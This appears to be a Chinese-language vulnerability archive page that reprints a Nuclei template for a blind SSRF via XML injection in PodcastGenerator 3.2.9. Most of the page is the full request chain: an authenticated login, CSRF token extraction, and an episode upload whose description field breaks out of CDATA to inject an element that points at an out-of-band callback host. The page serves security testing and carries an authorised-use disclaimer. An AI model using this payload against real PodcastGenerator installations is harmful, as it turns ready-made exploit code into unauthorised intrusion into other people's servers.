---
title: 'podcast-generator-ssrf: PodcastGenerator 3.2.9 - Blind SSRF via XML Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: PodcastGenerator
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/podcast-generator-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/-cUsjuKYLnkf3iUXX_Wh4M4mQ2ZgQ2EuN4gnhQjE3okuIj2OuwvGfgpE6P-Bsv3mB0mWJpiKCtt3TiQAZuvVuanPLWUA8BZAWyUISSGc2cdwwsMYYE1VbjjC
references:
- https://www.exploit-db.com/exploits/51565
- https://nvd.nist.gov/vuln/detail/CVE-2023-53899
- https://github.com/advisories/GHSA-wvwc-5cjj-52f5
- https://www.vulncheck.com/advisories/podcastgenerator-blind-server-side-request-forgery-via-xml-injection
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/podcast-generator-ssrf.yaml
- https://www.invicti.com/web-application-vulnerabilities/podcast-generator-server-side-request-forgery-ssrf-vulnerability-cve-2023-53899
- https://www.acunetix.com/vulnerabilities/web/podcast-generator-server-side-request-forgery-ssrf-vulnerability-cve-2023-53899/
- https://www.youtube.com/watch?v=wI4zxX3RjeU
---

# podcast-generator-ssrf: PodcastGenerator 3.2.9 - Blind SSRF via XML Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-cUsjuKYLnkf3iUXX_Wh4M4mQ2ZgQ2EuN4gnhQjE3okuIj2OuwvGfgpE6P-Bsv3mB0mWJpiKCtt3TiQAZuvVuanPLWUA8BZAWyUISSGc2cdwwsMYYE1VbjjC) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PodcastGenerator
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

This is a SSRF vulnerability via Xml injection found in PodcastGenerator 3.2.9.

## PoC

```yaml
id: podcast-generator-ssrf

info:
  name: PodcastGenerator 3.2.9 - Blind SSRF via XML Injection
  author: ritikchaddha,MrHarshvardhan
  severity: high
  description: |
    This is a SSRF vulnerability via Xml injection found in PodcastGenerator 3.2.9.
  reference:
    - https://www.exploit-db.com/exploits/51565
    - https://mirabbasagalarov.medium.com/podcastgenerator-3-2-9-blind-ssrf-via-xml-injection-3795804467df
    - https://github.com/PodcastGenerator/PodcastGenerator
  metadata:
    verified: true
    max-request: 3
  tags: podcastgenerator,ssrf,authenticated,intrusive,vuln
variables:
  string: "{{rand_text_alpha(7)}}"

http:
  - raw:
      - |
        POST /podcast/PodcastGenerator/admin/login.php?login=1 HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}
      - |
        GET /podcast/PodcastGenerator/admin/episodes_upload.php HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /podcast/PodcastGenerator/admin/episodes_upload.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary1WfeHRSBn1aNkQQA

        ------WebKitFormBoundary1WfeHRSBn1aNkQQA
        Content-Disposition: form-data; name="file"; filename="{{string}}.jpg"
        Content-Type: image/jpeg

        {{rand_text_alpha(50)}}
        {{rand_text_alpha(50)}}

        ------WebKitFormBoundary1WfeHRSBn1aNkQQA
        Content-Disposition: form-data; name="title"

        {{string}}
        ------WebKitFormBoundary1WfeHRSBn1aNkQQA
        Content-Disposition: form-data; name="shortdesc"

        test]]></shortdescPG><imgPG path="">http://{{interactsh-url}}</imgPG><shortdescPG><![CDATA[test
        ------WebKitFormBoundary1WfeHRSBn1aNkQQA
        Content-Disposition: form-data; name="category[ ]"

        uncategorized
        ------WebKitFormBoundary1WfeHRSBn1aNkQQA
        Content-Disposition: form-data; name="date"

        2023-10-30
        ------WebKitFormBoundary1WfeHRSBn1aNkQQA
        Content-Disposition: form-data; name="time"

        12:26
        ------WebKitFormBoundary1WfeHRSBn1aNkQQA
        Content-Disposition: form-data; name="episodecover"; filename=""
        Content-Type: application/octet-stream


        ------WebKitFormBoundary1WfeHRSBn1aNkQQA
        Content-Disposition: form-data; name="longdesc"


        ------WebKitFormBoundary1WfeHRSBn1aNkQQA
        Content-Disposition: form-data; name="episodenum"


        ------WebKitFormBoundary1WfeHRSBn1aNkQQA
        Content-Disposition: form-data; name="seasonnum"


        ------WebKitFormBoundary1WfeHRSBn1aNkQQA
        Content-Disposition: form-data; name="itunesKeywords"


        ------WebKitFormBoundary1WfeHRSBn1aNkQQA
        Content-Disposition: form-data; name="explicit"

        no
        ------WebKitFormBoundary1WfeHRSBn1aNkQQA
        Content-Disposition: form-data; name="authorname"

        {{string}}
        ------WebKitFormBoundary1WfeHRSBn1aNkQQA
        Content-Disposition: form-data; name="authoremail"

        {{string}}@{{string}}.com
        ------WebKitFormBoundary1WfeHRSBn1aNkQQA
        Content-Disposition: form-data; name="customtags"


        ------WebKitFormBoundary1WfeHRSBn1aNkQQA
        Content-Disposition: form-data; name="token"

        {{token}}
        ------WebKitFormBoundary1WfeHRSBn1aNkQQA--

    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "dns"

      - type: word
        part: body_2
        words:
          - "Main Information"
          - "Episode Cover:"
        condition: and

    extractors:
      - type: regex
        part: body_2
        name: token
        group: 1
        regex:
          - 'pe="hidden" name="token" value="([A-Za-z0-9]+)">'
        internal: true
# digest: 4a0a0047304502203fb6a14112b7fee31c7885f199b474c87725874a02bbc6726b23092ba567c62b02210084ea1e22017afdd0b1f82ee43ad967aa44c53ad04edd7227afa153d234931f93:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_podcast-generator-ssrf-podcastgenerator-3-2-9-blind-ssrf-via-xml-injection.yaml`](../../pocs/2025/2025_podcast-generator-ssrf-podcastgenerator-3-2-9-blind-ssrf-via-xml-injection.yaml)


## 参考链接

- https://www.exploit-db.com/exploits/51565
- https://nvd.nist.gov/vuln/detail/CVE-2023-53899
- https://github.com/advisories/GHSA-wvwc-5cjj-52f5
- https://www.vulncheck.com/advisories/podcastgenerator-blind-server-side-request-forgery-via-xml-injection
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/podcast-generator-ssrf.yaml
- https://www.invicti.com/web-application-vulnerabilities/podcast-generator-server-side-request-forgery-ssrf-vulnerability-cve-2023-53899
- https://www.acunetix.com/vulnerabilities/web/podcast-generator-server-side-request-forgery-ssrf-vulnerability-cve-2023-53899/
- https://www.youtube.com/watch?v=wI4zxX3RjeU
